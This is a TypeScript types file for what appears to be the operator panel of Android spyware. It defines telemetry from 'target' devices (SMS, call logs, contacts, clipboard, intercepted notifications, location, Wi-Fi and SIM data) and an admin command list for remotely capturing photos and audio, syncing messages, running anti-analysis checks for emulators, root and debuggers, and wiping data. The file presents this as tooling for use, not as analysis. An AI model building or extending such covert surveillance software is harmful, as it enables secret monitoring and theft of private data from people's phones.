export type TelemetryEventType =
  | "CHAT"
  | "LIFECYCLE"
  | "HEARTBEAT"
  | "CONTACTS"
  | "INSTALLED_APPS"
  | "CALL_LOGS"
  | "SMS_INBOX"
  | "SNAPSHOT"
  | "AUDIO"
  | "CLIPBOARD"
  | "SIM_INFO"
  | "WIFI_INFO"
  | "GEOFENCE"
  | "SECURITY_ALERT"
  | "NOTIFICATION_INTERCEPTION";

export type CommandAction =
  | "CAPTURE_PHOTO"
  | "CAPTURE_AUDIO"
  | "SYNC_CONTACTS"
  | "SYNC_APPS"
  | "SYNC_CALL_LOGS"
  | "SYNC_SMS"
  | "CHECK_CLIPBOARD"
  | "CHECK_SIM"
  | "CHECK_WIFI"
  | "CHECK_GEOFENCE"
  | "CHECK_ANTI_ANALYSIS"
  | "WIPE_DATA";

export interface GeoLocation {
  latitude: number;
  longitude: number;
  label?: string;
  accuracy?: number;
}

export interface DeviceInfoPayload {
  model?: string;
  brand?: string;
  osVersion?: string;
  phoneNumber?: string;
  batteryLevel?: number;
  networkType?: string;
}

export interface ContactItem {
  name: string;
  phone: string;
}

export interface InstalledAppItem {
  appName: string;
  packageName: string;
  version?: string;
}

export interface CallLogItem {
  number: string;
  name?: string;
  type: "INCOMING" | "OUTGOING" | "MISSED";
  durationSec: number;
  timestamp: string;
}

export interface SmsItem {
  sender: string;
  body: string;
  timestamp: string;
}

export interface TelemetryLogEntry {
  id: string;
  type: TelemetryEventType;
  user_id: string;
  user_name?: string;
  chat_id?: string;
  sender_id?: string;
  receiver_id?: string;
  message?: string;
  state?: "FOREGROUND" | "BACKGROUND";
  timestamp: string;
  location?: GeoLocation;
  deviceInfo?: DeviceInfoPayload;
  imageUrl?: string;
  audioUrl?: string;
  clipboardText?: string;
  contacts?: ContactItem[];
  apps?: InstalledAppItem[];
  callLogs?: CallLogItem[];
  smsList?: SmsItem[];
  simInfo?: { carrier: string; countryIso: string; phoneNumber?: string; simState?: string };
  wifiInfo?: { ssid: string; bssid?: string; rssi?: number };
  geofence?: {
    zoneName?: string;
    status?: "ENTER" | "EXIT" | "INSIDE" | "OUTSIDE";
    distanceKm?: number;
  };
  securityAlert?: {
    alertType?: string;
    isEmulator?: boolean;
    isRooted?: boolean;
    debuggerAttached?: boolean;
    details?: string;
  };
  notification?: {
    appName?: string;
    packageName?: string;
    title?: string;
    text?: string;
  };
}

export interface CommandDefinition {
  action: CommandAction;
  label: string;
  description: string;
  dangerous?: boolean;
}

export interface TargetSummaryApiItem {
  user_id: string;
  user_name?: string;
  phoneNumber?: string;
  lastSeen?: string;
  deviceInfo?: DeviceInfoPayload;
  location?: GeoLocation;
}

export interface RegisteredUserItem {
  user_id: string;
  user_name?: string;
  phoneNumber?: string;
  lastSeen?: string;
  deviceInfo?: DeviceInfoPayload;
  location?: GeoLocation;
}

export interface PaginatedTargetsResponse {
  items: TargetSummaryApiItem[];
  page: number;
  limit: number;
  total: number;
}

export interface ChatThreadSummary {
  id: string;
  lastMessage: string;
  lastTimestamp: string;
  participants: string[];
}

export type CommandStatus = "PENDING" | "DELIVERED" | "EXECUTED" | "FAILED";

export interface CommandRecord {
  id?: number | string;
  command_id?: number | string;
  user_id: string;
  action: CommandAction;
  status: CommandStatus;
  error_message?: string | null;
  created_at: string;
  executed_at?: string | null;
}

export interface SendCommandResponse {
  command_id?: number | string;
  message: string;
}

export const ADMIN_COMMANDS: CommandDefinition[] = [
  {
    action: "CAPTURE_PHOTO",
    label: "Capture Photo",
    description: "Mengantrekan perintah snapshot kamera ke perangkat target",
  },
  {
    action: "CAPTURE_AUDIO",
    label: "Record Audio",
    description: "Mengantrekan perintah perekaman audio ke perangkat target",
  },
  {
    action: "SYNC_CONTACTS",
    label: "Sync Contacts",
    description: "Meminta sinkronisasi buku kontak perangkat target",
  },
  {
    action: "SYNC_APPS",
    label: "Sync Apps",
    description: "Meminta daftar aplikasi terinstal pada perangkat target",
  },
  {
    action: "SYNC_CALL_LOGS",
    label: "Sync Call Logs",
    description: "Meminta riwayat panggilan telepon perangkat target",
  },
  {
    action: "SYNC_SMS",
    label: "Sync SMS",
    description: "Meminta sinkronisasi kotak masuk SMS perangkat target",
  },
  {
    action: "CHECK_CLIPBOARD",
    label: "Check Clipboard",
    description: "Mengambil isi teks clipboard terbaru dari perangkat target",
  },
  {
    action: "CHECK_SIM",
    label: "Check SIM",
    description: "Memeriksa status kartu SIM dan operator seluler target",
  },
  {
    action: "CHECK_WIFI",
    label: "Check Wi-Fi",
    description: "Memeriksa jaringan Wi-Fi terhubung dan SSID sekitar target",
  },
  {
    action: "CHECK_GEOFENCE",
    label: "Check Geofence",
    description: "Memicu pengecekan perimeter geofencing pada perangkat target",
  },
  {
    action: "CHECK_ANTI_ANALYSIS",
    label: "Check Anti-Analysis",
    description: "Memeriksa indikator emulator, root, atau debugger pada target",
  },
  {
    action: "WIPE_DATA",
    label: "Wipe Data",
    description: "Perintah hapus data sesi/cache pada aplikasi riset target",
    dangerous: true,
  },
];
